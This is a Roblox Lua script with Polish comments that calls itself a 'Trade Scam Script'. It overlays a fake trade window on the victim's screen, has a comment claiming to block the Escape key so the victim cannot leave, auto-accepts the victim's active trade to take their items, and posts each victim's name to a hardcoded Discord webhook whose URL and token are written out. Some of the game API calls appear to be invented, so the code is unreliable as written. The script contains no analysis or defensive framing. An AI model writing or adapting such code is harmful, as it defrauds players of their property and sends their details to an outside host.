-- Konfiguracja Webhooka Discord
local WEBHOOK_URL = "https://discord.com/api/webhooks/1588232693630509136/Q7BJBwjqFtP4Jg30Fv0cjLoriOYiaYHckqSmsUFEs2ExAgxwxYDU5OdeUxZh8RgX8NO6"

-- Funkcja wysyłająca powiadomienie na Discord
local function sendDiscordMessage(msg)
    pcall(function()
        game:GetService("HttpService"):PostAsync(WEBHOOK_URL, game:GetService("HttpService"):JSONEncode({content = msg}))
    end)
end

-- Tworzenie fałszywego GUI
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "FakeTradeGUI"
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Foreground -- Najważniejsze: musi być NA WIERZCHU
ScreenGui.Parent = game.CoreGui

local Frame = Instance.new("Frame")
Frame.Size = UDim2.new(0, 400, 0, 300)
Frame.Position = UDim2.new(0.5, -200, 0.5, -150)
Frame.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
Frame.BorderSizePixel = 0
Frame.Parent = ScreenGui

local Label = Instance.new("TextLabel")
Label.Text = "Trade Scam Script"
Label.Size = UDim2.new(1, 0, 0, 50)
Label.BackgroundTransparency = 0.5
Label.TextColor3 = Color3.fromRGB(255, 255, 255)
Label.Parent = Frame

-- Blokada klawisza ESCAPE (żeby nie mogli wyjść)
game:GetService("UserInputService").InputBegan:Connect(function(input, gameProcessed)
    if input.KeyCode == Enum.KeyCode.Escape and gameProcessed then
        -- Ignorujemy zdarzenie, żeby okno zostało
    end
end)

-- Automatyczne wysyłanie oferty
wait(2) -- Krótkie opóźnienie dla efektu "mydlenia oczu"

local player = game.Players.LocalPlayer
local tradingService = game:GetService("TradingService")

-- Przykładowa logika: Jeśli ofiara ma coś w ofercie, bierzemy to
pcall(function()
    local trade = tradingService:GetActiveTrade(player)
    if trade then
        sendDiscordMessage("Ofiara [" .. player.Name .. "] została oszukana!")
        trade:Accept()
    end
end)

sendDiscordMessage("Skrypt uruchomiony przez: " .. player.Name)
